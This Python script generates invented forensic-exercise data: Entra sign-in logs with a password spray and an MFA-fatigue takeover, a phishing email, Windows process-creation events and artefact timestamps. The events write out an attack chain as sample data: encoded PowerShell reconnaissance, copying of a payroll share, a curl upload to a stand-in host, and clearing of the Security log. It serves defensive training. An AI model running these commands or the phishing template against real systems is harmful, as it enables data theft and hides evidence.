#!/usr/bin/env python3
"""Rebuild the sample data: python samples/make_samples.py

Everything is invented. Addresses come from ranges reserved for documentation
(RFC 5737) and domains use the reserved .example ending. The same seed always
gives the same files, so a change here is easy to review.
"""
import base64
import csv
import random
import uuid
from datetime import datetime, timedelta, timezone
from email.message import EmailMessage
from pathlib import Path

HERE = Path(__file__).parent
EAT = timezone(timedelta(hours=3))
VICTIM = "j.wambua"
ATTACKER, SPRAYER, OFFICE = "203.0.113.77", "203.0.113.201", "192.0.2.10"
STAFF = """a.kamau b.otieno c.wanjiru d.mutua e.achieng f.kiprop g.mwikali h.abdi i.njoroge j.wambua k.chebet
l.omondi m.nyambura n.kariuki o.barasa p.wekesa r.atieno s.maina t.koech w.muthoni""".split()


def write_csv(name, rows):
    with open(HERE / name, "w", newline="", encoding="utf-8") as handle:
        writer = csv.DictWriter(handle, rows[0].keys(), lineterminator="\n")
        writer.writeheader()
        writer.writerows(rows)


def signins():
    """A working week of cloud sign-ins, using column names from a Microsoft Entra export."""
    rng = random.Random(20260105)
    rows = []
    browsers = [("Edge 143.0.0", "Windows10"), ("Chrome 143.0.0", "Windows10"), ("Mobile Safari 18.6", "Ios 18.6")]
    apps = ["Office 365 Exchange Online", "Microsoft Teams", "Office 365 SharePoint Online", "OfficeHome"]
    home = {user: f"198.51.100.{20 + n}" for n, user in enumerate(STAFF)}
    device = {user: rng.choice(browsers) for user in STAFF}

    def guid():
        return str(uuid.UUID(int=rng.getrandbits(128), version=4))

    ids = {user: guid() for user in STAFF + ["svc-reports"]}

    def add(when, user, ip, code=0, place="Nairobi, Nairobi Area, KE", client=None, app=None, mfa=""):
        reason = {0: "Other.", 50126: "Error validating credentials due to invalid username or password.",
                  500121: "Authentication failed during strong authentication request.",
                  50074: "Strong Authentication is required."}[code]
        browser, system = client or device.get(user, ("Python Requests 2.32", ""))
        rows.append({
            "Date (UTC)": when.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"), "Request ID": guid(),
            "Correlation ID": guid(), "User ID": ids[user], "User": user.replace(".", " ").title(),
            "Username": f"{user}@corp.example", "User type": "Member", "Application": app or rng.choice(apps),
            "IP address": ip, "Location": place,
            "Status": {0: "Success", 50074: "Interrupted"}.get(code, "Failure"), "Sign-in error code": code,
            "Failure reason": reason, "Client app": "Browser", "Browser": browser, "Operating System": system,
            "Multifactor authentication result": mfa})

    monday = datetime(2026, 1, 5, tzinfo=EAT)
    for day in range(5):
        for user in STAFF:
            if rng.random() < 0.06:
                continue  # on leave or in the field
            start = monday + timedelta(days=day, hours=7, minutes=rng.randint(20, 130), seconds=rng.randint(0, 59))
            if rng.random() < 0.10:  # an ordinary mistyped password
                add(start - timedelta(seconds=rng.randint(15, 60)), user, OFFICE, 50126)
            if rng.random() < 0.12:
                add(start - timedelta(seconds=9), user, OFFICE, 50074)
            add(start, user, OFFICE)
            for _ in range(rng.randint(0, 3)):
                add(start + timedelta(minutes=rng.randint(30, 480), seconds=rng.randint(0, 59)), user, OFFICE)
            if day > 0 and rng.random() < 0.10:  # evening work from home
                add(monday + timedelta(days=day, hours=19, minutes=rng.randint(10, 150)), user, home[user])
        # A reporting account that runs every night, as service accounts do.
        add(monday + timedelta(days=day, hours=22, seconds=4), "svc-reports", OFFICE, app="Office 365 SharePoint Online")
    # A colleague on a real business trip: a new place, but nothing else unusual.
    for hour in (9, 14):
        add(monday + timedelta(days=3, hours=hour, minutes=12), "l.omondi", "198.51.100.200", place="Kampala, Kampala, UG")

    # Slow password spray against many accounts. None succeeds.
    spray = monday + timedelta(hours=14)
    for n, user in enumerate(rng.sample([u for u in STAFF if u != VICTIM], 14)):
        add(spray + timedelta(seconds=n * 37 + rng.randint(0, 9)), user, SPRAYER, 50126, "Amsterdam, Noord-Holland, NL", ("Chrome 109.0.0", "Windows10"))
    # The Midnight Login: a stolen password, then repeated MFA prompts until one is approved.
    night = datetime(2026, 1, 5, 23, 10, 52, tzinfo=timezone.utc)
    client = ("Chrome 142.0.0", "Windows10")
    for seconds in (0, 32, 66, 105, 143):
        add(night + timedelta(seconds=seconds), VICTIM, ATTACKER, 500121, "Amsterdam, Noord-Holland, NL", client, "OfficeHome",
            "MFA denied; user declined the authentication")
    add(night + timedelta(seconds=186), VICTIM, ATTACKER, 0, "Amsterdam, Noord-Holland, NL", client, "OfficeHome",
        "MFA completed in Azure AD")
    rows.sort(key=lambda row: row["Date (UTC)"], reverse=True)  # exports list the newest first
    write_csv("entra_signins.csv", rows)


def phishing():
    """A complete message with routing headers, a plain part, an HTML part and an attachment."""
    message = EmailMessage()
    for name, value in [
        ("Return-Path", "<accounts@supplier-invoices.example>"),
        ("Received", "from mx01.corp.example (10.20.0.25) by mbx02.corp.example (10.20.0.31) with ESMTPS; Mon, 05 Jan 2026 16:42:09 +0300"),
        ("Received", "from mail.supplier-invoices.example (mail.supplier-invoices.example [203.0.113.140]) by mx01.corp.example with ESMTPS id 4dkR7x2Lq9z3vB for <j.wambua@corp.example>; Mon, 05 Jan 2026 16:42:08 +0300"),
        ("Received", "from [127.0.0.1] (localhost) by mail.supplier-invoices.example with ESMTPA; Mon, 05 Jan 2026 13:42:05 +0000"),
        ("Authentication-Results", "mx01.corp.example; spf=softfail smtp.mailfrom=supplier-invoices.example; dkim=none; dmarc=fail header.from=supplier-invoices.example"),
        ("From", '"Accounts Receivable" <accounts@supplier-invoices.example>'),
        ("Reply-To", "billing-desk@invoice-support.example"),
        ("To", "j.wambua@corp.example"),
        ("Subject", "Overdue invoice INV-20418, action required today"),
        ("Date", "Mon, 05 Jan 2026 16:42:05 +0300"),
        ("Message-ID", "<20260105134205.7F31A2@mail.supplier-invoices.example>"),
        ("X-Mailer", "PHPMailer 6.9.1"),
    ]:
        message[name] = value
    link = "https://supplier-invoices.example/corp/login?id=INV-20418&u=j.wambua"
    message.set_content(f"Dear customer,\n\nInvoice INV-20418 is 14 days overdue. A late fee applies from midnight.\n\nView the invoice: {link}\n\nAccounts Receivable\n", cte="quoted-printable")
    message.add_alternative(f"""<html><body style="font-family:Arial">
<p>Dear customer,</p><p>Invoice <b>INV-20418</b> is 14 days overdue. A late fee applies from midnight.</p>
<p><a href="{link}">https://portal.corp.example/invoices/INV-20418</a></p>
<img src="https://supplier-invoices.example/t/9f2c.gif" width="1" height="1"></body></html>""", subtype="html", cte="base64")
    pdf = (b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
           b"3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 100]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n")
    message.add_attachment(pdf, maintype="application", subtype="pdf", filename="INV-20418.pdf")
    message.set_boundary("----=_Part_81023_1187702.1767620525")
    for part in message.walk():
        if part.get_content_type() == "multipart/alternative":
            part.set_boundary("----=_Part_81024_5520931.1767620525")
    (HERE / "phishing_email.eml").write_bytes(message.as_bytes())


def process_events():
    """Process creation events (4688) laid out like: wevtutil qe Security /f:text"""
    def encode(text):
        return base64.b64encode(text.encode("utf-16-le")).decode()

    system, shell = r"C:\Windows\System32", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    machine, person = ("FIN-WS-07$", "0x3E7"), (VICTIM, "0x5E3A91C")
    inventory = encode("Get-CimInstance Win32_LogicalDisk | Select-Object DeviceID,FreeSpace | ConvertTo-Json")
    search = encode(r'whoami /groups; net group "Finance" /domain; Get-ChildItem \\FIN-SRV-02\Payroll$ -Recurse | Select-Object FullName,Length')
    outer = encode("powershell.exe -NoP -EncodedCommand " + encode(
        r"Copy-Item \\FIN-SRV-02\Payroll$\2025 C:\Users\Public\tmp -Recurse"))
    events = [
        ("20:00:03", machine, rf"{system}\taskhostw.exe", rf"{system}\svchost.exe", "taskhostw.exe"),
        ("20:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("20:31:44", machine, rf"{system}\SearchProtocolHost.exe", rf"{system}\SearchIndexer.exe", "SearchProtocolHost.exe Global_UsGthrFltPipeMssGthrPipe_S-1-5-18"),
        ("21:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("22:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("23:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("23:21:34", person, rf"{system}\userinit.exe", rf"{system}\winlogon.exe", rf"{system}\userinit.exe"),
        ("23:21:35", person, r"C:\Windows\explorer.exe", rf"{system}\userinit.exe", r"C:\Windows\Explorer.EXE"),
        ("23:22:10", person, r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", r"C:\Windows\explorer.exe", '"msedge.exe" --no-startup-window --win-session-start'),
        ("23:29:10", person, shell, r"C:\Windows\explorer.exe", f"powershell.exe -NoP -W Hidden -Enc {search}"),
        ("23:29:11", person, rf"{system}\whoami.exe", shell, '"C:\\Windows\\system32\\whoami.exe" /groups'),
        ("23:29:12", person, rf"{system}\net.exe", shell, '"C:\\Windows\\system32\\net.exe" group Finance /domain'),
        ("23:30:58", machine, rf"{system}\wuauclt.exe", rf"{system}\svchost.exe", "wuauclt.exe /RunHandlerComServer"),
        ("23:34:05", person, shell, r"C:\Windows\explorer.exe", f"powershell.exe -w hidden -e {outer}"),
        ("23:38:09", person, r"C:\Program Files\7-Zip\7z.exe", shell, r"7z.exe a -tzip C:\Users\Public\docs.zip C:\Users\Public\tmp\*"),
        ("23:51:40", person, rf"{system}\curl.exe", shell, "curl.exe https://files.cloud-drop.example/"),
        ("23:52:19", person, rf"{system}\curl.exe", shell, r"curl.exe -F file=@C:\Users\Public\docs.zip https://files.cloud-drop.example/upload"),
        ("00:05:27", (VICTIM, "0x5E3A8F7"), rf"{system}\wevtutil.exe", shell, "wevtutil.exe cl Security"),
    ]
    blocks = []
    for number, (clock, (account, logon), process, parent, command) in enumerate(events):
        sid = "S-1-5-18" if account.endswith("$") else "S-1-5-21-3623811015-3361044348-30300820-1147"
        blocks.append(f"""Event[{number}]:
  Log Name: Security
  Source: Microsoft-Windows-Security-Auditing
  Date: {"2026-01-06" if clock < "12" else "2026-01-05"}T{clock}.{(number * 7919 + 1031) % 1000:03}0000Z
  Event ID: 4688
  Task: Process Creation
  Level: Information
  Keyword: Audit Success
  Computer: FIN-WS-07.corp.example
  Description:
A new process has been created.

Creator Subject:
\tSecurity ID:\t\t{sid}
\tAccount Name:\t\t{account}
\tAccount Domain:\t\tCORP
\tLogon ID:\t\t{logon}

Process Information:
\tNew Process ID:\t\t{hex(0x1A00 + number * 0x94)}
\tNew Process Name:\t{process}
\tCreator Process Name:\t{parent}
\tProcess Command Line:\t{command}
""")
    (HERE / "security_4688.txt").write_text("\n".join(blocks), encoding="utf-8", newline="\n")


def timestamps():
    """The same few minutes as different artefacts record them."""
    def since(year, units, text):
        delta = datetime.fromisoformat(text + "+00:00") - datetime(year, 1, 1, tzinfo=timezone.utc)
        return (delta.days * 86400 + delta.seconds) * units + delta.microseconds * units // 10**6

    lines = ["# value  where it was found"]
    for value, source in [
        (since(1601, 10**6, "2026-01-05T13:47:42.318000"), "Chrome History, visits.visit_time (WebKit)"),
        (since(1601, 10**7, "2026-01-05T23:38:10.447182"), "NTFS $MFT, docs.zip created (FILETIME)"),
        (since(1970, 10**3, "2026-01-05T23:52:19.204000"), "Web proxy JSON log, event time (Unix milliseconds)"),
        (since(2001, 1, "2026-01-05T23:13:58"), "iPhone notification for the approved MFA prompt (Apple Cocoa)"),
        (since(1970, 1, "2026-01-06T00:05:27"), "Linux log server, message received (Unix seconds)"),
        (since(1, 10**7, "2026-01-05T23:14:06"), "VPN client database, session start (.NET ticks)"),
    ]:
        lines.append(f"{value}  {source}")
    (HERE / "artefact_timestamps.txt").write_text("\n".join(lines) + "\n", encoding="utf-8", newline="\n")


if __name__ == "__main__":
    signins()
    phishing()
    process_events()
    timestamps()
    print("Samples rebuilt in", HERE)
